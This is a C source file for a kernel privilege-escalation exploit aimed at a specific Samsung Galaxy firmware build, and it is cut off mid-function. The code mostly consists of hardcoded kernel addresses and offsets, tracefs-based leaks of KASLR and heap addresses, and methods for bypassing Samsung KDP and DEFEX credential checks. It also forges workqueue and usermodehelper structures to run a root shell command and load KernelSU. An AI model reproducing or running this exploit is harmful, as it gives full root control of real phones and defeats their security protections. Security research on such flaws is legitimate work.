/*
 * CVE-2026-98260 - posix cpu timers: uid-0 shell + KernelSU late-load
 * Experimental port: Galaxy S26 Ultra (SM-S948Q, m3q), BZK6.
 * Derived from k-o-n-t-o-r/sm-s936b-cve-2026-98260 (MIT).
 * Kernel : 6.12.69-android16-6-p342046c-abogkiS948QOPS1BZK6-4k
 * SELinux: Enforcing
 * Patches: absent
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 *
 * Every target address and structure offset was re-derived from this exact
 * image's symbol table, BTF, and disassembly. Runtime tracing derives the
 * per-boot slide, direct-map base, object addresses, PFNs, and reclaim
 * ownership.
 *
 * Adapted from woshigenm/CVE-2026-98260 (MIT) and the other 98260 ports.
 * The trigger, slab layout and offsets are the same; the do_timer_create
 * call site and the tracefs event ids are per-build and are re-derived here.
 *
 * The published endgame is `umhpipe-ksu`: redirect pipe->bufs to a stable
 * user-backed fake pipe buffer, traverse the live system_unbound_wq, and
 * queue a fake call_usermodehelper work item that late-loads the pinned
 * Samsung KDP/RKP/DEFEX KernelSU v3.2.5 module.
 *
 * The trigger leaves a stale timerqueue node; every failed plant parks
 * without reaping (a reaped uncontrolled node panics this kernel).  Reboot
 * is the only cleanup.  Event ids and the linear-map base are discovered at
 * runtime; the tracefs metadata files are not readable from the shell domain.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <grp.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/ioctl.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/ipc.h>
#include <sys/msg.h>
#include <sys/uio.h>
#include <termios.h>

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3
#define PAGE 4096UL
#define SOCKBUF 8192

/* S936BXXUDDZJB 6.6.127: do_timer_create+0xa8, return address of the
 * kmem_cache_alloc(posix_timers_cache, GFP_KERNEL|__GFP_ZERO) call. */
#define STATIC_TIMER_SITE 0xffffffc0804de07cULL
#define TIMER_SITE_LOW21 0xde07cULL
/* posix_timers_cache object: sizeof(struct k_itimer) on this build.
 * The cache has no SLAB_HWCACHE_ALIGN, so bytes_req == bytes_alloc. */
#define TIMER_ALLOC 0x100ULL

/* cred_jar: sizeof(struct cred) (184) and the HWCACHE_ALIGN bytes_alloc. */
#define CRED_REQ 0xb8ULL
#define CRED_ALLOC 0xc0ULL
/* Samsung KDP's ro-cred cache: cred_kdp is 0xd8 bytes and the live
 * cred_jar_ro cache reports a 0x100-byte allocation at runtime.
 * prepare_ro_creds() moves the live task->cred onto one of these right
 * after prepare_exec_creds(), so the 0xc0 object is already stale. */
#define CRED_REQ_KDP 0xd8ULL
#define CRED_ALLOC_KDP 0x100ULL

/* S936BXXUDDZJB link-time addresses (symtab) and BTF field offsets. */
#define SELINUX_STATE_STATIC 0xffffffc082b0eec8ULL
#define PANIC_ON_WARN_STATIC 0xffffffc08285ade0ULL
/*
 * Samsung KDP: security_integrity_current() panics with
 * "KDP CRED PROTECTION VIOLATION" when task->cred is not a KDP-tracked
 * cred.  With kdp_enable == 0 every kdp_* cred helper falls back to
 * cred->usage and security_integrity_current() skips the check, so the
 * fake cred survives the wake.  Address from EZIF/EZJ1 vmlinux
 * (kallsyms kdp_enable - 0x90000 boot slide).
 */
#define KDP_ENABLE_STATIC 0xffffffc081c3b3b0ULL
/* Kernel image mapping: link-time VA base and the physical load address
 * reported by the boot chain.  KDP protects the image alias of its control
 * page, but the linear-map alias of the same physical page is writable. */
#define KERNEL_VA_BASE 0xffffffc080160000ULL
#define KERNEL_PHYS_REGION_BASE 0xc7000000ULL
#define KERNEL_PHYS_REGION_END 0xcc000000ULL
#define KERNEL_PHYS_START_GUESS 0xc7800000ULL
#define KERNEL_IMAGE_SIZE 0x02c00000ULL
#define KERNEL_PHYS_STEP 0x10000ULL
#define PAGE_OFFSET 0xffffff8000000000ULL
/*
 * workqueue UMH injection (fusion-s24u install_workqueue_umh_root, ported
 * to this 6.6 kernel's exact offsets).  A fake work_struct whose func is
 * call_usermodehelper_exec_work is linked into the idle system_unbound_wq
 * pool worklist; the kernel then spawns our helper as a legitimate root
 * usermodehelper, which sidesteps Samsung DEFEX entirely (no cred forgery
 * for it to catch).  Offsets verified against vmlinux.elf disasm:
 *   wq->dfl_pwq 0xb0
 *   pwq->pool 0x00, pwq->wq 0x08, pwq->work_color 0x10 (dword+16),
 *   pwq->nr_in_flight 0x1c+4*color, pwq->nr_active 0x5c, max_active 0x60
 *   pool->worklist 0x28, pool->nr_workers 0x38, pool->nr_idle 0x3c
 *   work->data 0x00 (pwq|color<<4|5), work->entry 0x08, work->func 0x18
 */
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc081bdf250ULL
#define UMH_EXEC_WORK_STATIC 0xffffffc08061d9d0ULL
/* call_usermodehelper_exec_work invokes cleanup if set, otherwise kfree(info).
 * The fake subprocess_info is a pinned user page and must never reach kfree.
 * BZK6 umh_keys_cleanup has the matching CFI type and calls key_put(data);
 * info->data remains NULL, and key_put(NULL) returns immediately. */
#define UMH_NOFREE_CLEANUP_STATIC 0xffffffc080a920a8ULL
#define LINUX_BANNER_STATIC 0xffffffc0817658a8ULL
#define KIMAGE_VADDR_STATIC 0xffffffc081bdb000ULL
#define KIMAGE_VOFFSET_STATIC 0xffffffc081bdb008ULL
/*
 * Workqueue heap addresses captured from the successful EZIF CVE-43499
 * UMH run (same 6.1.162 kernel image; vmalloc/boot allocations are
 * deterministic).  The EZIF payload reads these through its physical R/W;
 * the timer exploit has no read, so reuse the observed values and let the
 * UMH validation/log tell us if they moved.
 */
#define UMH_WQ_ADDR 0ULL
#define UMH_POOL_ADDR 0ULL
/* pipe read primitive: fake pipe_buffer ops and the struct page array base
 * (arm64 VMEMMAP_START; memstart_addr is the payload's 0x80000000). */
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc08152bb08ULL
#define PIPE_INFO_SITE_STATIC 0xffffffc0803f5b48ULL
#define PIPE_BUFS_SITE_STATIC 0xffffffc0803f5bc0ULL
/* BZK6 copy_page_to_iter maps struct page through
 * 0x00ffffd000000000 + (page << 6), then applies the 0xff address tag.
 * The old 0xfffffffe00000000 base mapped PFN 0x9af548 to an unmapped
 * 0xffffff592f548000 and caused a pipe_read kernel panic. */
#define VMEMMAP_BASE 0xfffffffec0000000ULL
#define MEMSTART_ADDR 0x80000000ULL
#define LINEAR_MAP_BASE 0xffffff7f80000000ULL
#define STRUCT_PAGE_SIZE 0x40ULL
#define PIPE_INFO_BUF_OFF 0xa8
#define PIPE_BUF_FAKE_OFF 0x28
#define WQ_DFL_PWQ_OFF 0xc0
#define WQ_NAME_OFF 0xd0
#define WQ_FLAGS_OFF 0x100
#define PWQ_POOL_OFF 0x00
#define PWQ_WQ_OFF 0x08
#define PWQ_WORK_COLOR_OFF 0x10
#define PWQ_NR_IN_FLIGHT_OFF 0x1c
#define PWQ_NR_ACTIVE_OFF 0x60
#define PWQ_MAX_ACTIVE_OFF 0 /* removed in 6.12; do not write */
#define POOL_WORKLIST_OFF 0x28
#define WORK_DATA_OFF 0x00
#define WORK_ENTRY_OFF 0x08
#define WORK_FUNC_OFF 0x18
#define PTY_SLAVE_ALLOC_SITE_STATIC 0xffffffc080d17754ULL
#define PTY_MASTER_ALLOC_SITE_STATIC 0xffffffc080d17770ULL
#define FLUSH_TO_LDISC_STATIC 0xffffffc08037f384ULL
#define PTY_BUF_WORK_OFF 0x8
#define PTY_BUF_SENTINEL_OFF 0x60
#define PTY_BUF_TAIL_OFF 0x90
/*
 * subprocess_info / completion layouts (fusion-s24u root.c, layout matches
 * this kernel's struct subprocess_info: work(48) complete path argv envp
 * wait retval init cleanup data).
 */
struct umh_completion
{
    unsigned done;
    unsigned pad0;
    unsigned lock;
    unsigned pad1;
    unsigned long long next;
    unsigned long long prev;
};
struct umh_kernel_data
{
    struct umh_completion completion; /* 32 */
    char path[256];                  /* the helper binary to exec */
    char arg[16];                    /* "-c" */
    char command[512];               /* proof command */
    unsigned long long argv[4];
    unsigned long long envp[1];
};
struct umh_subprocess_info
{
    unsigned char work[32]; /* BZK6 work_struct: data/entry/func */
    unsigned long long complete;
    unsigned long long path;
    unsigned long long argv;
    unsigned long long envp;
    int wait;
    int retval;
    unsigned long long init;
    unsigned long long cleanup;
    unsigned long long data;
};
#define ROOT_UMH_WORK_OFF 0x100  /* fake work/subprocess_info in marker page */
#define ROOT_UMH_DATA_OFF 0x800  /* umh_kernel_data inside the reclaimed page */
#define ROOT_UMH_PWQ_OFF 0xc00   /* fake pool_workqueue inside the page */
#define ROOT_UMH_WQ_OFF 0xe00    /* BZK6: private bound-style workqueue */
#define ROOT_UMH_PATH "/system/bin/sh"
#define ROOT_PROOF_PATH "/data/local/tmp/root-proof.txt"
#define ROOT_PROOF_TMP "/data/local/tmp/.root-proof.tmp"
#define KSU_ACTION_PATH "/data/local/tmp/timer-dfroot-handoff.sh"
#define KSU_LOADER_PATH "/data/local/tmp/ksud-s25u-kdp"
#define ROOT_UMH_COMMAND \
    "test \"$(/system/bin/id -u)\" = 0 && umask 022" \
    " && /system/bin/id > " ROOT_PROOF_TMP \
    " && /system/bin/cat /proc/self/attr/current >> " ROOT_PROOF_TMP \
    " && echo ROOT_SHELL_OK >> " ROOT_PROOF_TMP \
    " && /system/bin/mv -f " ROOT_PROOF_TMP " " ROOT_PROOF_PATH
#define KSU_UMH_COMMAND \
    "exec /system/bin/sh " KSU_ACTION_PATH

_Static_assert(sizeof(struct umh_completion) == 0x20,
               "completion layout mismatch");
_Static_assert(sizeof(struct umh_subprocess_info) == 0x60,
               "subprocess_info layout mismatch");
_Static_assert(__builtin_offsetof(struct umh_subprocess_info, complete) == 0x20,
               "subprocess_info.complete mismatch");
_Static_assert(__builtin_offsetof(struct umh_subprocess_info, path) == 0x28,
               "subprocess_info.path mismatch");
_Static_assert(__builtin_offsetof(struct umh_subprocess_info, argv) == 0x30,
               "subprocess_info.argv mismatch");
_Static_assert(__builtin_offsetof(struct umh_subprocess_info, envp) == 0x38,
               "subprocess_info.envp mismatch");
_Static_assert(__builtin_offsetof(struct umh_subprocess_info, wait) == 0x40,
               "subprocess_info.wait mismatch");
_Static_assert(__builtin_offsetof(struct umh_subprocess_info, cleanup) == 0x50,
               "subprocess_info.cleanup mismatch");
_Static_assert(__builtin_offsetof(struct umh_subprocess_info, data) == 0x58,
               "subprocess_info.data mismatch");
_Static_assert(ROOT_UMH_WORK_OFF + sizeof(struct umh_subprocess_info) <=
                   ROOT_UMH_DATA_OFF,
               "work and helper data overlap");
_Static_assert(ROOT_UMH_DATA_OFF + sizeof(struct umh_kernel_data) <=
                   ROOT_UMH_PWQ_OFF,
               "helper data and fake pwq overlap");
_Static_assert(ROOT_UMH_PWQ_OFF + 0x200 <= PAGE,
               "fake pwq exceeds marker page");
_Static_assert(ROOT_UMH_WQ_OFF + 0x140 <= PAGE,
               "fake workqueue exceeds marker page");
/*
 * DEFEX credential-violation bypass: task_defex_check_creds() calls
 * get_task_creds(), which looks the task up in creds_fast_hash
 * (0xffffffc00a5c6d08, .data - writable, unlike the creds_fast_hash_ready
 * gate in rodata).  A NULL bucket entry makes get_task_creds return
 * stored uid 0, which matches the forged uid 0, so check_creds returns 0
 * (no violation) via the +0x740 path ("mov w0, wzr; ret", verified).
 * creds_hash is an 8-byte pointer array indexed directly by pid when
 * pid <= 0x8000.
 */
#define CREDS_FAST_HASH_STATIC 0xffffffc082b934e0ULL
#define CRED_UID_OFF 0x8ULL
/* securebits: clearing it drops Android's SECURE_NOROOT, so an euid=0
 * exec grants the bounding-set capabilities again. */
#define CRED_SECUREBITS_OFF 0x28ULL

/* task_struct::cred and dup_task_struct()'s task_struct_cachep call site. */
#define OFF_TASK_CRED 0x900ULL
#define TASK_ALLOC_LOW21 0x124584ULL
#define TASK_ALLOC_BYTES 0x1640ULL
/* Unslid call sites (from vmlinux.elf): prepare_creds' kmem_cache_alloc
 * return address and dup_task_struct's kmem_cache_alloc_node return
 * address.  The runtime slide is 64KB-granular, so sites are matched as
 * site_static + slide. */
#define CRED_SITE_STATIC 0ULL
#define TASK_SITE_STATIC 0xffffffc080324584ULL
#define FULLCAP 0x1ffffffffffULL

/* Link-time symbols for the fake cred's refcounted sub-objects. */
#define ROOT_USER_STATIC 0xffffffc0828822e0ULL
#define INIT_USER_NS_STATIC 0xffffffc082882068ULL
#define INIT_UCOUNTS_STATIC 0xffffffc082883ca0ULL
#define INIT_GROUPS_STATIC 0xffffffc0828837a8ULL
/* Only capability/selinux/integrity are built in and only SELinux wants a
 * cred blob, so lsm_set_blob_sizes() leaves its offset at 0. */
#define SELINUX_BLOB_OFF 0x8ULL
#define SELINUX_SID_KERNEL 1U

#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552

struct child_report
{
    int magic;
    int uid, euid;
    int setuid_ret, setuid_errno;
    int ruid, reuid, rsuid;
};

static _Atomic int g_go, g_stop, g_locker_started, g_locker_cpu;
static _Atomic int g_exec_tid, g_target_tgid;
static void *g_frag_base;
static size_t g_frag_len;
static int g_ready_w = -1, g_ack_r = -1, g_tid_w = -1;
static int g_timer_go_r = -1, g_timer_go_w = -1;
static int g_cpu = CPU_TRIG;
static unsigned long long g_base;
static unsigned long long g_slide; /* virtual-address relocation only */
static int g_slide_set;
static unsigned long long g_phys_load;
static int g_phys_load_set;
static int g_held;
static unsigned long long g_pipe_addr;
static unsigned long long g_pipe_bufs;
static int g_pipe_info_hits, g_pipe_buf_hits;
static unsigned long long g_pipe_target_page;
static unsigned int g_pipe_target_off;
static int g_pipe_self;
static unsigned long long g_read_addr;
static int g_pipe_write;
static int g_pipe_backing_active;
static int g_use_alt_pool;
static int g_umh_pipe;
static int g_umh_dry;
static int g_umh_ksu;
static int g_pty_mode;
static unsigned long long g_pty_port;
static int g_pty_master = -1, g_pty_slave = -1;
static unsigned long long g_umh_wq, g_umh_pwq, g_umh_pool;
/*
 * True while the root child runs with task->cred pointing into the fake
 * pool page: that page must not be freed (park_forever skips the drain).
 */
static int g_cred_live;
static int g_fake_stage;
static unsigned long long g_child_task;
static int g_umh_stage;
static unsigned g_t_page_alloc, g_t_page_free;

static void logf(const char *fmt, ...);

static void slab_usage(const char *tag)
{
    FILE *f = fopen("/proc/slabinfo", "r");
    char line[256];

    if (!f)
        return;
    while (fgets(line, sizeof(line), f))
    {
        unsigned active = 0, total = 0;

        if (strncmp(line, "posix_timers_cache", 18))
            continue;
        if (sscanf(line, "posix_timers_cache %u %u", &active, &total) == 2)
            logf("[slab] %s active=%u total=%u\n", tag, active, total);
        break;
    }
    fclose(f);
}

static void logf(const char *fmt, ...)
{
    va_list ap;

    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    (void)fflush(stdout);
    (void)fsync(STDOUT_FILENO);
}

static int wr(const char *p, const char *s)
{
    int fd = open(p, O_WRONLY);
    if (fd < 0)
        return -1;
    int r = write(fd, s, strlen(s));
    close(fd);
    return r < 0 ? -1 : 0;
}

static ssize_t write_nointr(int fd, const void *buf, size_t len)
{
    ssize_t result;

    do
        result = write(fd, buf, len);
    while (result < 0 && errno == EINTR);
    return result;
}

static void pin(int cpu)
{
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    sched_setaffinity(0, sizeof(set), &set);
}

static int required_cpus_available(void)
{
    cpu_set_t allowed;
    static const int required[] = {1, 2, 3};

    CPU_ZERO(&allowed);
    if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0)
    {
        logf("[-] cannot read CPU affinity errno=%d\n", errno);
        return 0;
    }
    for (unsigned i = 0; i < sizeof(required) / sizeof(required[0]); i++)
        if (!CPU_ISSET(required[i], &allowed))
        {
            logf("[-] required CPU %d unavailable in this shell's cpuset; "
                 "use normal wireless ADB or Shizuku\n", required[i]);
            return 0;
        }
    return 1;
}
static unsigned u32(const unsigned char *b, size_t o)
{
    unsigned v;
    memcpy(&v, b + o, 4);
    return v;
}
static unsigned long long u64(const unsigned char *b, size_t o)
{
    unsigned long long v;
    memcpy(&v, b + o, 8);
    return v;
}

static void enable_events(void)
{
    static const char *evs[] = {
        "enable_event:kmem:kmem_cache_alloc\n",
        /* dup_task_struct() allocates via kmem_cache_alloc_node; without
         * this event the child task_struct address is never traced. */
        "enable_event:kmem:kmem_cache_alloc_node\n",
        "enable_event:kmem:mm_page_free\n",
        "enable_event:kmem:mm_page_alloc\n",
        /* pipe_inode_info is kmalloc(0xb8) (kmalloc-192); enable the
         * kmalloc tracepoint (in the kmem group) so the pipe leak can see
         * it. */
        "enable_event:kmem:kmalloc\n",
    };
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
}

static void cleanup_calibration_events(void)
{
    static const char *evs[] = {
        "!enable_event:kmem:kmem_cache_alloc\n",
        "!enable_event:kmem:kmem_cache_alloc_node\n",
        "!enable_event:kmem:mm_page_free\n",
        "!enable_event:kmem:mm_page_alloc\n",
        "!enable_event:kmem:kmalloc\n",
    };
    wr(TR "/tracing_on", "0");
    for (unsigned i = 0; i < sizeof(evs) / sizeof(evs[0]); i++)
        wr(TR "/events/kmem/rss_stat/trigger", evs[i]);
    wr(TR "/buffer_size_kb", "7");
}

static void set_pipe_events(int on)
{
    static const char *names[] = {"kmalloc", "mm_page_alloc",
                                  "mm_page_free"};
    char cmd[128];

    for (unsigned i = 0; i < sizeof(names) / sizeof(names[0]); i++)
    {
        if (on)
            snprintf(cmd, sizeof(cmd),
                     "enable_event:kmem:%s:unlimited\n", names[i]);
        else
            snprintf(cmd, sizeof(cmd), "disable_event:kmem:%s\n", names[i]);
        wr(TR "/events/kmem/rss_stat/trigger", cmd);
    }
}


static void drain_cpu(int cpu)
{
    unsigned char tmp[65536];
    char path[128];
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return;
    while (read(fd, tmp, sizeof(tmp)) > 0)
        ;
    close(fd);
}
static void trace_start(void)
{
    wr(TR "/tracing_on", "0");
    wr(TR "/trace", "\n");
    drain_cpu(g_cpu);
    wr(TR "/tracing_on", "1");
}
static void trace_stop(void) { wr(TR "/tracing_on", "0"); }

static long read_cpu(int cpu, unsigned char *buf, size_t cap)
{
    char path[128];
    size_t tot = 0;
    snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0)
        return -1;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);
        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    close(fd);
    return (long)tot;
}

static int is_kernel_ptr(unsigned long long v)
{
    return (v >> 48) == 0xffffULL;
}

/*
 * Raw ftrace field layout (per-boot ids have no readable metadata):
 *   kmem_cache_alloc: [i-4] pid, [i] site, [i+8] ptr, [i+16] req, [i+24] alloc
 *   mm_page_alloc/free: [i-8] type, [i-4] pid, [i] pfn, [i+8] order
 */
static int scan_timer_allocs(const unsigned char *b, size_t n, int pid,
                             unsigned long long *out, int max,
                             unsigned long long *first_site)
{
    /*
     * Identify the k_itimer allocation site dynamically.  The KASLR slide on
     * this kernel has sub-2MB granularity, so the low 21 bits of the call
     * site are not constant across boots and must not be compared against a
     * hard-coded value.  Instead, the target allocations (CLOCK_*_CPUTIME
     * timer_create) all come from a single call site (do_timer_create), so
     * the dominant site among this pid's TIMER_ALLOC kernel allocations is
     * that call site.
     */
    unsigned long long cand_site[8];
    int cand_cnt[8];
    int nc = 0;

    for (int k = 0; k < 8; k++)
        cand_site[k] = 0, cand_cnt[k] = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr;
        int f = 0;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        ptr = u64(b, i + 8);
        if (u64(b, i + 16) != TIMER_ALLOC ||
            u64(b, i + 24) != TIMER_ALLOC || !is_kernel_ptr(ptr))
            continue;
        for (int k = 0; k < nc; k++)
            if (cand_site[k] == site)
            {
                cand_cnt[k]++;
                f = 1;
                break;
            }
        if (!f && nc < 8)
        {
            cand_site[nc] = site;
            cand_cnt[nc] = 1;
            nc++;
        }
    }
    if (!nc)
        return 0;
    {
        int best = 0;

        for (int k = 1; k < nc; k++)
            if (cand_cnt[k] > cand_cnt[best])
                best = k;
        unsigned long long dom = cand_site[best];
        int total = 0;

        for (size_t i = 8; i + 32 <= n; i += 4)
        {
            unsigned long long site, ptr;

            if (u32(b, i - 4) != (unsigned)pid)
                continue;
            site = u64(b, i);
            if (site != dom)
                continue;
            ptr = u64(b, i + 8);
            if (u64(b, i + 16) != TIMER_ALLOC ||
                u64(b, i + 24) != TIMER_ALLOC || !is_kernel_ptr(ptr))
                continue;
            if (!total && first_site)
                *first_site = site;
            if (total < max)
                out[total] = ptr;
            total++;
        }
        return total;
    }
}

static int pointers_unique(const unsigned long long *ptrs, int n)
{
    for (int i = 0; i < n; i++)
        for (int j = i + 1; j < n; j++)
            if (ptrs[i] == ptrs[j])
                return 0;
    return 1;
}

static int scan_cred_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *site_out,
                            unsigned long long *ptr_out)
{
    int found = 0, kdp_found = 0, site_set = 0;

    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64(b, i);
        req = u64(b, i + 8);
        alloc = u64(b, i + 16);
        if (!is_kernel_ptr(ptr) ||
            !((req == CRED_REQ && alloc == CRED_ALLOC) ||
              (req == CRED_REQ_KDP && alloc == CRED_ALLOC_KDP)))
            continue;
        site = u64(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        logf("  [credscan] cred=%#llx site_low=%#llx req=%#llx alloc=%#llx "
             "(n=%d)\n", ptr, site & 0x1fffff, req, alloc, found);
        /*
         * Keep the FIRST normal-cred (0xc0) call site: it is
         * prepare_exec_creds(), used to derive the KASLR slide.  For the
         * live credential prefer the Samsung KDP ro-cred from the 0xd0
         * cache that prepare_ro_creds() installs during commit_creds.
         */
        if (alloc == CRED_ALLOC && !site_set)
        {
            *site_out = site;
            site_set = 1;
        }
        if (req == CRED_REQ_KDP && alloc == CRED_ALLOC_KDP)
        {
            *ptr_out = ptr;
            kdp_found = 1;
        }
        else if (!kdp_found)
        {
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

/* Leak the pipe_inode_info address from the kmalloc/kmem trace. */
static void scan_pipe_alloc(const unsigned char *b, size_t n, int pid)
{
    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long ptr, req, alloc, site;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64(b, i);
        req = u64(b, i + 8);
        alloc = u64(b, i + 16);
        site = u64(b, i - 8);
        if (!is_kernel_ptr(ptr))
            continue;
        if (req == 0xb8 && alloc == 0xc0 &&
            (!PIPE_INFO_SITE_STATIC || !g_slide_set ||
             site == PIPE_INFO_SITE_STATIC + g_slide))
        {
            g_pipe_info_hits++;
            if (g_pipe_info_hits == 1)
                g_pipe_addr = ptr;
            logf("[pipeleak] info=%#llx site=%#llx\n", ptr, site);
        }
        else if (req == 0x280 && alloc == 0x400 &&
                 (!PIPE_BUFS_SITE_STATIC || !g_slide_set ||
                  site == PIPE_BUFS_SITE_STATIC + g_slide))
        {
            g_pipe_buf_hits++;
            if (g_pipe_buf_hits == 1)
                g_pipe_bufs = ptr;
            logf("[pipeleak] bufs=%#llx alloc=%#llx site=%#llx\n",
                 ptr, alloc, site);
        }
    }
}

/* The first of pty_unix98_install's two 0x1b0 allocations is the slave
 * tty_port. A write to the master queues slave_port->buf.work. This scanner
 * is used only by the isolated PTY experiment, never by the packaged app. */
static int scan_pty_port_alloc(const unsigned char *b, size_t n, int pid,
                               unsigned long long *slave)
{
    unsigned long long site[2] = {0, 0}, ptr[2] = {0, 0};
    int count = 0;

    for (size_t i = 16; i + 24 <= n; i += 4)
    {
        unsigned long long p, req, alloc, s;

        if (u32(b, i - 12) != (unsigned)pid)
            continue;
        s = u64(b, i - 8);
        p = u64(b, i);
        req = u64(b, i + 8);
        alloc = u64(b, i + 16);
        if (req != 0x1b0 || alloc != 0x200 || !is_kernel_ptr(p))
            continue;
        if (count < 2)
        {
            site[count] = s;
            ptr[count] = p;
        }
        count++;
    }
    logf("[pty] port allocations=%d first=%#llx/%#llx "
         "second=%#llx/%#llx\n", count, ptr[0], site[0], ptr[1], site[1]);
    if (count != 2 ||
        site[0] != PTY_SLAVE_ALLOC_SITE_STATIC + g_slide ||
        site[1] != PTY_MASTER_ALLOC_SITE_STATIC + g_slide ||
        ptr[0] == ptr[1] || (ptr[0] & 0x1ff) || (ptr[1] & 0x1ff))
        return -1;
    *slave = ptr[0];
    return 0;
}

static int prepare_pty_port(unsigned char *raw)
{
    struct termios saved, term;
    struct pollfd pfd;
    char path[64], ch = 0;
    unsigned int index = 0;
    int unlocked = 0;
    long n;

    trace_start();
    g_pty_master = open("/dev/ptmx", O_RDWR | O_NOCTTY | O_CLOEXEC);
    if (g_pty_master < 0 ||
        ioctl(g_pty_master, TIOCSPTLCK, &unlocked) ||
        ioctl(g_pty_master, TIOCGPTN, &index))
    {
        trace_stop();
        logf("[-] PTY master setup failed errno=%d\n", errno);
        return -1;
    }
    snprintf(path, sizeof(path), "/dev/pts/%u", index);
    g_pty_slave = open(path, O_RDWR | O_NOCTTY | O_CLOEXEC);
    if (g_pty_slave < 0 || tcgetattr(g_pty_slave, &saved))
    {
        trace_stop();
        logf("[-] PTY slave setup failed errno=%d\n", errno);
        return -1;
    }
    term = saved;
    cfmakeraw(&term);
    if (tcsetattr(g_pty_slave, TCSANOW, &term) ||
        write(g_pty_master, "P", 1) != 1)
    {
        trace_stop();
        logf("[-] PTY prime failed errno=%d\n", errno);
        return -1;
    }
    pfd.fd = g_pty_slave;
    pfd.events = POLLIN;
    if (poll(&pfd, 1, 2000) != 1 || read(g_pty_slave, &ch, 1) != 1 ||
        ch != 'P')
    {
        trace_stop();
        logf("[-] PTY prime not delivered errno=%d value=%02x\n",
             errno, (unsigned char)ch);
        return -1;
    }
    usleep(20000);
    trace_stop();
    n = read_cpu(g_cpu, raw, 48u << 20);
    if (n <= 0 || scan_pty_port_alloc(raw, (size_t)n, getpid(),
                                      &g_pty_port))
        return -1;
    logf("[+] PTY slave port=%#llx work=%#llx\n",
         g_pty_port, g_pty_port + 0x8);
    return 0;
}

/* Order-0 mm_page_alloc pfns for this pid, in trace order. */
static int scan_page_alloc_pfns(const unsigned char *b, size_t n, int pid,
                                unsigned long long *out, int max)
{
    int found = 0;

    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        unsigned long long pfn;
        unsigned int order;
        int dup = 0;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        order = u32(b, i + 8);
        if (order != 0)
            continue;
        pfn = u64(b, i);
        if (pfn >= (1ULL << 30))
            continue;
        for (int k = 0; k < found; k++)
            if (out[k] == pfn)
                dup = 1;
        if (dup)
            continue;
        logf("[pipepfn] pfn=%#llx order=%u idx=%d\n", pfn, order, found);
        if (found < max)
            out[found++] = pfn;
    }
    return found;
}

static int scan_task_allocs(const unsigned char *b, size_t n, int pid,
                            unsigned long long *out,
                            unsigned long long expect_site)
{
    int found = 0;

    for (size_t i = 8; i + 32 <= n; i += 4)
    {
        unsigned long long site, ptr, req, alloc;

        if (u32(b, i - 4) != (unsigned)pid)
            continue;
        site = u64(b, i);
        /*
         * The KASLR slide on this kernel has 64KB granularity, so a
         * hard-coded low-21-bit filter never matches.  Match the exact
         * runtime call site instead: dup_task_struct's
         * kmem_cache_alloc_node return address plus this boot's slide.
         */
        if (expect_site && site != expect_site)
            continue;
        ptr = u64(b, i + 8);
        req = u64(b, i + 16);
        alloc = u64(b, i + 24);
        if (!is_kernel_ptr(ptr))
            continue;
        /* task_struct_cachep object_size is sizeof(struct task_struct),
         * 0x12c0; it is 64-byte aligned so bytes_alloc is the same. */
        if (req != TASK_ALLOC_BYTES && alloc != TASK_ALLOC_BYTES)
            continue;
        *out = ptr;
        found++;
    }
    return found;
}

static int scan_page_free(const unsigned char *b, size_t n,
                          unsigned long long pfn)
{
    for (size_t i = 8; i + 12 <= n; i += 4)
    {
        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) == g_t_page_free)
            return 1;
    }
    return 0;
}

struct page_pair
{
    unsigned long long pfn;
    unsigned alloc_type, free_type, hits;
};

/*
 * Page event ids are assigned at boot and the tracefs metadata is root-only.
 * Allocate/free anonymous pages and pair the same pfn: first alloc, then free.
 */
static int discover_page_types(unsigned char *raw)
{
    struct page_pair pairs[2048];
    int np = 0, me = getpid();
    size_t len = 1024 * PAGE;
    unsigned char *m;
    long n;

    memset(pairs, 0, sizeof(pairs));
    trace_stop();
    wr(TR "/trace", "\n");
    for (int c = 0; c < 8; c++)
        drain_cpu(c);
    trace_start();
    m = mmap(NULL, len, PROT_READ | PROT_WRITE,
